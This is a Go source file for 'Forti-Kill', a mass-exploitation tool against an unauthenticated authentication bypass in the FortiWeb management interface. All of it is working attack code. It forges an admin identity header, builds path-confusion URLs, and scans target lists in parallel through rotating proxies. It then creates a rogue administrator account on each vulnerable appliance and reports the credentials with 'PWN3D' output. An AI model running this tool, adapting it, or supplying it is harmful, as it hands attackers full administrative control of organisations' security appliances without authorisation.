// Forti-Kill: mass exploit for FortiWeb CVE-2026-142383, unauthenticated
// authentication bypass in the management GUI ("Path confusion vulnerability
// in GUI", FG-IR-26-280).
//
// Single-file Go tool, standard library only. Usage:
//   -list-target  file with one target per line: IP:PORT (or http(s)://host:port)
//   -target       inline target(s), comma separated (alternative to -list-target)
//   -proxy        optional file with one proxy per line: [http://][user:pass@]IP:PORT
//   -create       create an administrator on every vulnerable host
//   -exploit      full exploit without checks: POST the admin directly, then verify
//   -threads      number of parallel workers
//   -retries      attempts per target (network failures only)
//   -quiet        no banner and scan-start line
//   -silent       no banner, print only "PWN3D IP:PORT USERNAME:PASSWORD" (implies -quiet)
//   -out          results file, format by extension: .csv (default) / .json / .txt
//   -verbose      write extended per-request analysis to a separate txt file
//
// Console output is intentionally compact: one line per target, PWN3D on
// success. Machine-readable results go to the -out file (csv/json/txt by
// extension); per-request detail goes to the -verbose analysis file.
//
// For each target the scanner runs the same 4-step check as the Python PoC:
//   1. control   GET  /api/v2.0/cmdb/system/admin             (no headers)  -> must be 401/403
//   2. bypass    GET  /api/v2.0/system/status.systemstatus    (path-confusion URL) -> 200 = vulnerable
//   3. create    POST /api/v2.0/cmdb/system/admin             (only with -create)
//   4. verify    GET  /api/v2.0/cmdb/system/admin                                  -> new name listed
//
// Exit codes: 0 done, no vulnerable host found, 1 at least one host vulnerable, 2 fatal error.

package main

import (
	"bytes"
	"crypto/tls"
	"encoding/base64"
	"encoding/csv"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

const (
	cgiPath         = "cgi-bin/fwbcgi"
	apiPrefix       = "/api/v2.0/"
	adminPath       = "cmdb/system/admin"
	statusPath      = "system/status.systemstatus"
	forgedUser      = "admin"
	forgedProfile   = "prof_admin"
	forgedVdom      = "root"
	passwordSymbols = "!#$%*+@^~"
	maxBody         = 1 << 20
	bodyPreview     = 600
)

var (
	nameRe = regexp.MustCompile(`^[A-Za-z0-9_-]{1,35}$`)

	printMu sync.Mutex

	// silentMode: stdout carries only created accounts (IP:PORT user : pass)
	// and vulnerable addresses; everything else is suppressed.
	silentMode bool
)

const fortikillBanner = `
    __________  ____  __________   __ __ ______    __ 
   / ____/ __ \/ __ \/_  __/  _/  / //_//  _/ /   / / 
  / /_  / / / / /_/ / / /  / /   / ,<   / // /   / /  
 / __/ / /_/ / _, _/ / / _/ /   / /| |_/ // /___/ /___
/_/    \____/_/ |_| /_/ /___/  /_/ |_/___/_____/_____/
`

// ---------------------------------------------------------------------------
// core logic
// ---------------------------------------------------------------------------

// confusionPath builds /api/v2.0/<endpoint>%3f/<one ".." per segment>/cgi-bin/fwbcgi.
// Apache strips the ".." segments and serves /cgi-bin/fwbcgi (skipping the
// /api/v2.0/ handler and its login check); fwbcgi reads the raw URI, decodes
// %3f and cuts at "?", so it still sees /api/v2.0/<endpoint>.
func confusionPath(endpoint string) string {
	endpoint = strings.Trim(endpoint, "/")
	segments := append([]string{"api", "v2.0"}, strings.Split(endpoint, "/")...)
	dots := strings.TrimSuffix(strings.Repeat("../", len(segments)), "/")
	return fmt.Sprintf("/api/v2.0/%s%%3f/%s/%s", endpoint, dots, cgiPath)
}

// cgiinfoHeader is the base64 identity fwbcgi installs without checking a password.
func cgiinfoHeader() string {
	payload := fmt.Sprintf(`{"username":%q,"profname":%q,"vdom":%q,"loginname":%q}`,
		forgedUser, forgedProfile, forgedVdom, forgedUser)
	return base64.StdEncoding.EncodeToString([]byte(payload))
}

type client struct {
	hc   *http.Client
	base string
	ua   string
	det  *os.File // extended analysis file, nil when -verbose is off
}

// logf appends a line to the extended analysis file (no-op without -verbose).
// Without args the text is written verbatim, so '%' in passwords is safe.
func (c *client) logf(format string, args ...interface{}) {
	if c.det == nil {
		return
	}
	printMu.Lock()
	if len(args) == 0 {
		fmt.Fprintln(c.det, format)
	} else {
		fmt.Fprintf(c.det, format+"\n", args...)
	}
	printMu.Unlock()
}

// do sends one request. Redirects are not followed (ErrUseLastResponse),
// mirroring the NoRedirect handler of the Python PoC.
func (c *client) do(method, path string, headers map[string]string, body []byte) (int, string, error) {
	var reader io.Reader
	if body != nil {
		reader = bytes.NewReader(body)
	}
	req, err := http.NewRequest(method, c.base+path, reader)
	if err != nil {
		return 0, "", err
	}
	req.Header.Set("User-Agent", c.ua)
	req.Header.Set("Accept", "application/json")
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := c.hc.Do(req)
	if err != nil {
		c.logf("  %s %s -> ERROR: %v", method, path, err)
		return 0, "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, maxBody))
	text := string(raw)
	c.logf("  %s %s -> %d", method, path, resp.StatusCode)
	if b := strings.ReplaceAll(text, "\n", " "); len(b) > 0 {
		if len(b) > bodyPreview*2 {
			b = b[:bodyPreview*2] + "..."
		}
		c.logf("      body: %s", b)
	}
	return resp.StatusCode, text, nil
}

func (c *client) plain(endpoint string) (int, string, error) {
	// the object requested normally, without credentials
	return c.do(http.MethodGet, apiPrefix+endpoint, nil, nil)
}

func (c *client) bypass(method, endpoint string, body []byte) (int, string, error) {
	// the object through the path-confusion URL, with the guard header and a forged identity
	headers := map[string]string{"REDIRECT_STATUS": "200", "CgiInfo": cgiinfoHeader()}
	return c.do(method, confusionPath(endpoint), headers, body)
}

// ---------------------------------------------------------------------------
// answer classification
// ---------------------------------------------------------------------------

func parseJSON(text string) map[string]interface{} {
	var doc map[string]interface{}
	if strings.TrimSpace(text) == "" {
		return nil
	}
	if err := json.Unmarshal([]byte(text), &doc); err != nil {
		return nil
	}
	return doc
}

func isErrorEnvelope(doc map[string]interface{}) bool {
	if doc == nil {
		return false
	}
	if s, ok := doc["status"].(string); ok && s == "error" {
		return true
	}
	if _, ok := doc["status"].(float64); ok { // numeric status code (bool decodes as bool, not float64)
		return true
	}
	for _, key := range []string{"errmsg", "error_message", "error_messages"} {
		if v, ok := doc[key]; ok && v != nil {
			if s, isStr := v.(string); !isStr || s != "" {
				return true
			}
		}
	}
	// errors nested in "results" (create API: {"results":{"errcode":-206,"message":"..."}})
	switch r := doc["results"].(type) {
	case map[string]interface{}:
		if _, ok := r["errcode"]; ok {
			return true
		}
		if s, ok := r["message"].(string); ok && s != "" {
			return true
		}
	}
	return false
}

// records returns the dict entries of a cmdb answer: "results" is one entry
// or a list, "data" is a list.
func records(doc map[string]interface{}) []map[string]interface{} {
	var out []map[string]interface{}
	if doc == nil {
		return out
	}
	add := func(v interface{}) {
		switch x := v.(type) {
		case map[string]interface{}:
			out = append(out, x)
		case []interface{}:
			for _, it := range x {
				if m, ok := it.(map[string]interface{}); ok {
					out = append(out, m)
				}
			}
		}
	}
	if v, ok := doc["results"]; ok {
		add(v)
	}
	if v, ok := doc["data"]; ok {
		add(v)
	}
	return out
}

func recordName(record map[string]interface{}) string {
	if s, ok := record["name"].(string); ok {
		return s
	}
	return ""
}

// passwordLikelyOK reports whether a password plausibly satisfies the FortiWeb
// default password policy (>= 8 chars, and at least three of the four classes).
func passwordLikelyOK(pw string) bool {
	if len(pw) < 8 {
		return false
	}
	var hasLower, hasUpper, hasDigit, hasSymbol bool
	for i := 0; i < len(pw); i++ {
		c := pw[i]
		switch {
		case c >= 'a' && c <= 'z':
			hasLower = true
		case c >= 'A' && c <= 'Z':
			hasUpper = true
		case c >= '0' && c <= '9':
			hasDigit = true
		default:
			hasSymbol = true
		}
	}
	classes := [4]bool{hasLower, hasUpper, hasDigit, hasSymbol}
	n := 0
	for _, b := range classes {
		if b {
			n++
		}
	}
	return n >= 3
}

// shortBody returns a single-line truncated view of a response body, for details.
func shortBody(text string) string {
	s := strings.ReplaceAll(strings.ReplaceAll(text, "\n", " "), "\r", " ")
	if len(s) > 200 {
		s = s[:200] + "..."
	}
	return s
}

func describe(status int, text string) (string, string) {
	doc := parseJSON(text)
	if status == 200 && strings.TrimSpace(text) != "" && !isErrorEnvelope(doc) {
		return "served", ""
	}
	if status == 401 || status == 403 {
		return "refused", ""
	}
	if status >= 300 && status < 400 {
		return "redirect", "the target redirected; use the https address it gave"
	}
	if status == 200 && strings.TrimSpace(text) == "" {
		return "other", "200 with an empty body"
	}
	if isErrorEnvelope(doc) {
		short := strings.ReplaceAll(strings.ReplaceAll(text, "\n", " "), "\r", " ")
		if len(short) > 200 {
			short = short[:200]
		}
		return "other", "error answer: " + short
	}
	return "other", fmt.Sprintf("unexpected answer: HTTP %d", status)
}

// systemInfo pulls the interesting fields of the systemstatus answer.
func systemInfo(doc map[string]interface{}) (fw, serial, hostname string) {
	if doc == nil {
		return
	}
	results := doc["results"]
	switch r := results.(type) {
	case []interface{}:
		if len(r) == 0 {
			return
		}
		if m, ok := r[0].(map[string]interface{}); ok {
			results = m
		} else {
			return
		}
	case map[string]interface{}:
	default:
		return
	}
	m := results.(map[string]interface{})
	get := func(key string) string {
		if s, ok := m[key].(string); ok {
			return s
		}
		return ""
	}
	fw, serial, hostname = get("firmwareVersion"), get("serialNumber"), get("hostname")
	return
}

// ---------------------------------------------------------------------------
// scan
// ---------------------------------------------------------------------------

type options struct {
	create   bool
	username string // "" means generate per target
	password string // "" means generate once
	profile  string
	exploit  bool // skip control/bypass checks, POST the admin directly
}

type result struct {
	target   string
	state    string // CREATED / VULNERABLE / NOT VULNERABLE / UNCLEAR / ERROR
	detail   string
	fw       string
	serial   string
	username string
	password string
	profile  string
	// HTTP status codes of the two key requests (0 = connection failure)
	ctrlStatus   int
	bypassStatus int
	// exploitMode is true when -exploit was used (checks skipped, codes are 0)
	exploitMode bool
}

func (r result) short() string {
	switch r.state {
	case "CREATED":
		return fmt.Sprintf("ADMIN CREATED  %s / %s (%s)", r.username, r.password, r.profile)
	case "VULNERABLE":
		return "vulnerable (check only)"
	}
	if r.detail != "" {
		return r.detail
	}
	return ""
}

func (c *client) scan(t string, o options) result {
	c.logf("==================================================================")
	c.logf("TARGET %s", t)
	return c.scanInner(t, o, o.username)
}

func (c *client) scanInner(t string, o options, username string) (res result) {
	res = result{target: t, state: "ERROR", profile: o.profile, exploitMode: o.exploit}
	defer func() {
		line := fmt.Sprintf("RESULT: %s  http: %d -> %d  %s",
			res.state, res.ctrlStatus, res.bypassStatus, res.detail)
		if res.state == "CREATED" {
			line = fmt.Sprintf("RESULT: %s  admin=%s password=%s profile=%s fw=%s serial=%s",
				res.state, res.username, res.password, res.profile, res.fw, res.serial)
		}
		c.logf(line)
	}()

	var status int
	var text string
	var err error

	if !o.exploit {
		// 1. control: the administrator list, requested normally and without credentials
		c.logf("[1] control: admin list without credentials")
		status, text, err = c.plain(adminPath)
		res.ctrlStatus = status
		if err != nil {
			res.detail = "control request failed: " + err.Error()
			return res
		}
		kind, detail := describe(status, text)
		if kind == "served" {
			res.state, res.detail = "UNCLEAR", "control request answered without credentials, cannot tell"
			return res
		}
		if kind != "refused" {
			res.state, res.detail = "UNCLEAR", "unexpected control answer: "+detail
			return res
		}

		// 2. bypass: forged identity and the REDIRECT_STATUS header through the path-confusion URL
		c.logf("[2] bypass: system status through path-confusion URL")
		status, text, err = c.bypass(http.MethodGet, statusPath, nil)
		res.bypassStatus = status
		if err != nil {
			res.detail = "bypass request failed: " + err.Error()
			return res
		}
		kind, detail = describe(status, text)
		if kind != "served" {
			if kind == "refused" {
				res.state = "NOT VULNERABLE"
			} else {
				res.state, res.detail = "UNCLEAR", "bypass not served: "+detail
			}
			return res
		}
		res.state = "VULNERABLE"
		res.fw, res.serial, _ = systemInfo(parseJSON(text))
		if !o.create {
			return res
		}
	} else {
		c.logf("[*] -exploit: skipping control/bypass, POSTing the admin directly")
		res.state = "VULNERABLE" // presumed; verify below confirms (CREATED) or refutes
	}

	// 3. the name must be free, otherwise verification would prove nothing
	c.logf("[3] pre-check: is the name already in the admin list?")
	status, text, err = c.bypass(http.MethodGet, adminPath, nil)
	if err != nil {
		res.detail = "reading the administrator list failed: " + err.Error()
		return res
	}
	if status == 200 {
		for _, record := range records(parseJSON(text)) {
			if recordName(record) == username {
				res.detail = fmt.Sprintf("vulnerable, but admin '%s' already exists", username)
				return res
			}
		}
	}

	// create the administrator
	c.logf("[4] create admin: name=%s profile=%s", username, o.profile)
	body := fmt.Sprintf(`{"data":{"name":%q,"password":%q,"access-profile":%q}}`,
		username, o.password, o.profile)
	status, text, err = c.bypass(http.MethodPost, adminPath, []byte(body))
	if err != nil {
		res.detail = "create request failed: " + err.Error()
		return res
	}
	// any 4xx/5xx or an error envelope means the API refused the create
	if status >= 400 || isErrorEnvelope(parseJSON(text)) {
		res.detail = "API rejected the create request (HTTP " +
			fmt.Sprint(status) + "): " + shortBody(text)
		return res
	}

	// 5. verification: is the new name in the administrator list?
	c.logf("[5] verify: is the new name listed?")
	status, text, err = c.bypass(http.MethodGet, adminPath, nil)
	if err != nil {
		res.detail = "verification request failed: " + err.Error()
		return res
	}
	found := false
	for _, record := range records(parseJSON(text)) {
		if recordName(record) == username {
			found = true
			break
		}
	}
	if status != 200 || !found {
		res.state, res.detail = "UNCLEAR", fmt.Sprintf("account '%s' not found after POST", username)
		return res
	}
	res.state = "CREATED"
	res.username, res.password = username, o.password
	// -exploit skipped the checks, so the system info was never fetched;
	// pull it now so the output files stay complete.
	if res.fw == "" {
		c.logf("[6] fetch system info (fw/serial)")
		if st, tx, e := c.bypass(http.MethodGet, statusPath, nil); e == nil && st == 200 {
			res.fw, res.serial, _ = systemInfo(parseJSON(tx))
		}
	}
	return res
}

// ---------------------------------------------------------------------------
// input parsing
// ---------------------------------------------------------------------------

// parseTargetLine normalizes one target: IP:PORT, host:port, or
// [http|https]://host:port. Bare hosts get https and port 443.
func parseTargetLine(line string) (string, error) {
	line = strings.TrimSpace(line)
	if line == "" || strings.HasPrefix(line, "#") {
		return "", nil
	}
	if strings.Contains(line, "://") {
		u, err := url.Parse(line)
		if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
			return "", fmt.Errorf("bad target %q", line)
		}
		if u.Path != "" && u.Path != "/" {
			return "", fmt.Errorf("target %q must not contain a path", line)
		}
		return u.Scheme + "://" + u.Host, nil
	}
	if !strings.Contains(line, ":") {
		line += ":443"
	}
	return "https://" + line, nil
}

// parseTargets reads a file with one target per line.
func parseTargets(path string) ([]string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	var out []string
	for _, line := range strings.Split(string(data), "\n") {
		base, err := parseTargetLine(line)
		if err != nil {
			return nil, err
		}
		if base != "" {
			out = append(out, base)
		}
	}
	return out, nil
}

// parseInlineTargets parses a comma/space separated -target value.
func parseInlineTargets(value string) ([]string, error) {
	var out []string
	for _, part := range strings.FieldsFunc(value, func(r rune) bool { return r == ',' || r == ' ' || r == ';' }) {
		base, err := parseTargetLine(part)
		if err != nil {
			return nil, err
		}
		out = append(out, base)
	}
	return out, nil
}

// parseProxies reads lines of the form [http|https]://[user:pass@]IP:PORT.
// Bare IP:PORT is treated as an http proxy.
func parseProxies(path string) ([]string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	var out []string
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if !strings.Contains(line, "://") {
			line = "http://" + line
		}
		u, err := url.Parse(line)
		if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
			return nil, fmt.Errorf("bad proxy line %q (http/https proxies supported)", line)
		}
		out = append(out, line)
	}
	return out, nil
}

// ---------------------------------------------------------------------------
// main
// ---------------------------------------------------------------------------

func lock(f func()) {
	printMu.Lock()
	f()
	printMu.Unlock()
}

// addrShort renders the target as host:port (scheme stripped).
func addrShort(base string) string {
	s := base
	if i := strings.Index(s, "://"); i >= 0 {
		s = s[i+3:]
	}
	return s
}

// resultJSON is the jq-friendly shape of one scan result.
type resultJSON struct {
	State    string  `json:"state"`
	Target   string  `json:"target"`
	Address  string  `json:"address"`
	Ctrl     *int    `json:"ctrl"`     // nil when -exploit (check skipped)
	Bypass   *int    `json:"bypass"`   // nil when -exploit (check skipped)
	Firmware string  `json:"firmware,omitempty"`
	Serial   string  `json:"serial,omitempty"`
	Username string  `json:"username,omitempty"`
	Password string  `json:"password,omitempty"`
	Profile  string  `json:"profile"`
	Detail   string  `json:"detail,omitempty"`
}

// encodeCSV renders the results as a CSV table (RFC 4180 quoting).
func encodeCSV(results []result) string {
	var b bytes.Buffer
	w := csv.NewWriter(&b)
	w.Write([]string{"state", "address", "target", "ctrl", "bypass", "firmware", "serial", "username", "password", "profile", "detail"})
	for _, r := range results {
		ctrl, byp := fmt.Sprint(r.ctrlStatus), fmt.Sprint(r.bypassStatus)
		if r.exploitMode {
			ctrl, byp = "-", "-"
		}
		w.Write([]string{r.state, addrShort(r.target), r.target, ctrl, byp,
			r.fw, r.serial, r.username, r.password, r.profile, r.detail})
	}
	w.Flush()
	return b.String()
}

// encodeTXT renders the results as one readable line per target.
func encodeTXT(results []result) string {
	var b strings.Builder
	for _, r := range results {
		ctrl, byp := fmt.Sprint(r.ctrlStatus), fmt.Sprint(r.bypassStatus)
		if r.exploitMode {
			ctrl, byp = "-", "-"
		}
		b.WriteString(fmt.Sprintf("%s | %s | ctrl=%s bypass=%s | fw=%s | serial=%s | user=%s | pass=%s | %s\n",
			consoleState(r), addrShort(r.target), ctrl, byp, r.fw, r.serial, r.username, r.password, r.detail))
	}
	return b.String()
}

// encodeJSON renders the results as a pretty-printed JSON array.
func encodeJSON(results []result) ([]byte, error) {
	out := make([]resultJSON, 0, len(results))
	for _, r := range results {
		j := resultJSON{
			State:    r.state,
			Target:   r.target,
			Address:  addrShort(r.target),
			Profile:  r.profile,
			Detail:   r.detail,
			Firmware: r.fw,
			Serial:   r.serial,
			Username: r.username,
			Password: r.password,
		}
		if !r.exploitMode {
			c, b := r.ctrlStatus, r.bypassStatus
			j.Ctrl, j.Bypass = &c, &b
		}
		out = append(out, j)
	}
	return json.MarshalIndent(out, "", "  ")
}

// consoleState maps the internal state to the compact console label:
// a working bypass (vulnerable / created) is PWN3D, everything else keeps
// its name. The raw states (VULNERABLE, CREATED, ...) stay in -out / -verbose files.
func consoleState(r result) string {
	if r.state == "CREATED" || r.state == "VULNERABLE" {
		return "PWN3D"
	}
	return r.state
}

// printRes keeps the console minimal: address and the compact state.
// In -silent mode (no banner) only successful exploits are printed:
// PWN3D IP:PORT USERNAME:PASSWORD (no credentials in check-only runs).
func printRes(r result) {
	lock(func() {
		if silentMode {
			switch r.state {
			case "CREATED":
				fmt.Printf("PWN3D %s %s:%s\n", addrShort(r.target), r.username, r.password)
			case "VULNERABLE":
				fmt.Printf("PWN3D %s\n", addrShort(r.target))
			}
			return
		}
		fmt.Printf("%-24s %s\n", addrShort(r.target), consoleState(r))
	})
}

func main() {
	var (
		listTarget = flag.String("list-target", "", "file with targets, one per line: IP:PORT (or http(s)://host:port)")
		target     = flag.String("target", "", "inline target(s), comma separated (alternative to -list-target)")
		proxyFile  = flag.String("proxy", "", "optional file with proxies, one per line: [http://][user:pass@]IP:PORT")
		create     = flag.Bool("create", false, "create an administrator on every vulnerable host (default: check only)")
		username   = flag.String("username", "", "name of the new administrator (required with -create/-exploit)")
		password   = flag.String("password", "", "password of the new administrator (required with -create/-exploit)")
		profile    = flag.String("profile", "prof_admin", "access profile of the new administrator")
		workers    = flag.Int("threads", 10, "number of parallel workers")
		timeout    = flag.Float64("timeout", 15.0, "seconds per request")
		verifyTLS  = flag.Bool("verify-tls", false, "verify the server certificate (off by default, appliances are self-signed)")
		userAgent  = flag.String("user-agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "value of the User-Agent header")
		exploit    = flag.Bool("exploit", false, "full exploit without checks: POST the admin directly, then verify (implies -create)")
		verbose    = flag.Bool("verbose", false, "write extended per-request analysis to a separate txt file")
		outFile    = flag.String("out", "", "optional file to save results, format by extension: .csv (default) / .json / .txt")
		retries    = flag.Int("retries", 1, "attempts per target, 1 = no retry (retries network/ERROR only)")
		quiet      = flag.Bool("quiet", false, "no banner and scan-start line")
		silent     = flag.Bool("silent", false, "no banner, print only 'PWN3D IP:PORT USERNAME:PASSWORD' (implies -quiet)")
	)
	flag.Parse()

	if *silent {
		silentMode = true
		*quiet = true
	}

	if *retries < 1 {
		*retries = 1
	}
	if *listTarget == "" && *target == "" {
		fmt.Fprintln(os.Stderr, "[-] -list-target or -target is required")
		flag.Usage()
		os.Exit(2)
	}
	if *username != "" && !nameRe.MatchString(*username) {
		fmt.Fprintln(os.Stderr, "[-] -username may only use letters, digits, '_' and '-' (up to 35 characters)")
		os.Exit(2)
	}
	if (*create || *exploit) && (*username == "" || *password == "") {
		fmt.Fprintln(os.Stderr, "[-] -create/-exploit requires both -username and -password")
		os.Exit(2)
	}
	// warn if the password may not satisfy the FortiWeb password policy
	// (default: >= 8 chars and a mix of character classes), so the create
	// does not fail on the device with a "does not conform" answer.
	if (*create || *exploit) && !passwordLikelyOK(*password) {
		fmt.Fprintln(os.Stderr, "[-] -password looks too weak for the FortiWeb policy (use >= 8 chars with upper, lower, digit and symbol)")
	}
	if *workers < 1 {
		*workers = 1
	}

	var err error
	var targets []string
	if *listTarget != "" {
		targets, err = parseTargets(*listTarget)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] %v\n", err)
			os.Exit(2)
		}
	}
	if *target != "" {
		inline, err := parseInlineTargets(*target)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] %v\n", err)
			os.Exit(2)
		}
		targets = append(targets, inline...)
	}
	if len(targets) == 0 {
		fmt.Fprintln(os.Stderr, "[-] no targets given")
		os.Exit(2)
	}
	var proxies []string
	if *proxyFile != "" {
		proxies, err = parseProxies(*proxyFile)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] %v\n", err)
			os.Exit(2)
		}
	}

	// transport with optional round-robin proxy rotation
	tr := &http.Transport{
		TLSClientConfig:   &tls.Config{InsecureSkipVerify: !*verifyTLS},
		MaxIdleConns:      512,
		MaxIdleConnsPerHost: 8,
		IdleConnTimeout:   30 * time.Second,
	}
	if len(proxies) > 0 {
		var proxyIdx uint64
		tr.Proxy = func(*http.Request) (*url.URL, error) {
			i := atomic.AddUint64(&proxyIdx, 1) - 1
			return url.Parse(proxies[i%uint64(len(proxies))])
		}
	}
	hc := &http.Client{
		Transport: tr,
		Timeout:   time.Duration(*timeout * float64(time.Second)),
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	// -exploit implies -create
	*create = *create || *exploit
	opts := options{create: *create, username: *username, password: *password, profile: *profile, exploit: *exploit}
	mode := "check only"
	if *exploit {
		mode = "direct exploit (no checks)"
	} else if *create {
		mode = "create administrator"
	}

	// optional extended analysis file
	var detFile *os.File
	var detName string
	if *verbose {
		detName = "analysis.txt"
		if *outFile != "" {
			detName = strings.TrimSuffix(*outFile, filepath.Ext(*outFile)) + "_details.txt"
		}
		detFile, err = os.Create(detName)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] cannot create %s: %v\n", detName, err)
			os.Exit(2)
		}
		defer detFile.Close()
	}

	if !*quiet {
		fmt.Print(fortikillBanner)
		fmt.Printf("targets: %d | mode: %s | workers: %d | timeout: %.0fs", len(targets), mode, *workers, *timeout)
		if *retries > 1 {
			fmt.Printf(" | retries: %d", *retries)
		}
		if detName != "" {
			fmt.Printf(" | details: %s", detName)
		}
		fmt.Println()
	}

	// runPass scans a list of targets with the worker pool.
	runPass := func(list []string) []result {
		var (
			wg    sync.WaitGroup
			out   = make([]result, 0, len(list))
			outMu sync.Mutex
		)
		jobs := make(chan string, *workers*2)
		for w := 0; w < *workers; w++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				c := &client{hc: hc, ua: *userAgent, det: detFile}
				for t := range jobs {
					c.base = t
					res := c.scan(t, opts)
					outMu.Lock()
					out = append(out, res)
					outMu.Unlock()
					printRes(res)
				}
			}()
		}
		for _, t := range list {
			jobs <- t
		}
		close(jobs)
		wg.Wait()
		return out
	}

	results := runPass(targets)

	// retry network failures (ERROR) up to -retries attempts
	for attempt := 2; attempt <= *retries; attempt++ {
		var failed []string
		for _, r := range results {
			if r.state == "ERROR" {
				failed = append(failed, r.target)
			}
		}
		if len(failed) == 0 {
			break
		}
		if !*quiet {
			fmt.Printf("\n[*] retry %d/%d: %d failed target(s)\n", attempt-1, *retries-1, len(failed))
		}
		replaced := map[string]result{}
		for _, r := range runPass(failed) {
			replaced[r.target] = r
		}
		for i := range results {
			if nr, ok := replaced[results[i].target]; ok {
				results[i] = nr
			}
		}
	}

	// optional output file: format is picked by the -out extension
	// (.json -> JSON array, .txt -> plain lines, anything else -> CSV)
	if *outFile != "" {
		sort.Slice(results, func(i, j int) bool { return results[i].target < results[j].target })
		var data []byte
		var errW error
		switch strings.ToLower(filepath.Ext(*outFile)) {
		case ".json":
			data, errW = encodeJSON(results)
		case ".txt":
			data = []byte(encodeTXT(results))
		default:
			data = []byte(encodeCSV(results))
		}
		if errW != nil {
			fmt.Fprintf(os.Stderr, "[-] %v\n", errW)
			os.Exit(2)
		}
		if err := os.WriteFile(*outFile, data, 0o644); err != nil {
			fmt.Fprintf(os.Stderr, "[-] cannot write %s: %v\n", *outFile, err)
			os.Exit(2)
		}
		fmt.Fprintf(os.Stderr, "\n[*] Results saved to %s\n", *outFile)
	}

	// exit code: 1 when at least one host was pwned (vulnerable or created)
	for _, r := range results {
		if r.state == "CREATED" || r.state == "VULNERABLE" {
			os.Exit(1)
		}
	}
}
